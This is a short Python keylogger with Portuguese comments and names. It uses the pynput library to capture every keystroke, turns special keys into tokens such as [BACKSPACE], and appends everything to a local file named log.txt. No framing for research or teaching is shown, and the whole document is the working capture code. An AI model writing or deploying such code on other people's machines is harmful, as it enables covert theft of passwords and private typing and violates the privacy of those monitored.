from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift, keyboard.Key.shift_r,
    keyboard.Key.ctrl_l, keyboard.Key.ctrl_r,
    keyboard.Key.alt_l, keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
}

ESPECIAIS = {
    keyboard.Key.space: " ",
    keyboard.Key.enter: "\n",
    keyboard.Key.tab: "\t",
    keyboard.Key.backspace: "[BACKSPACE]",
    keyboard.Key.esc: "[ESC]",
}

def on_press(key):
    try:
        texto = key.char                      # tecla "normal"
    except AttributeError:                    # tecla especial (Key.*)
        if key in IGNORAR:
            return
        texto = ESPECIAIS.get(key, f"[{key.name}]")
    with open("log.txt", "a", encoding="utf-8") as f:
        f.write(texto)

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()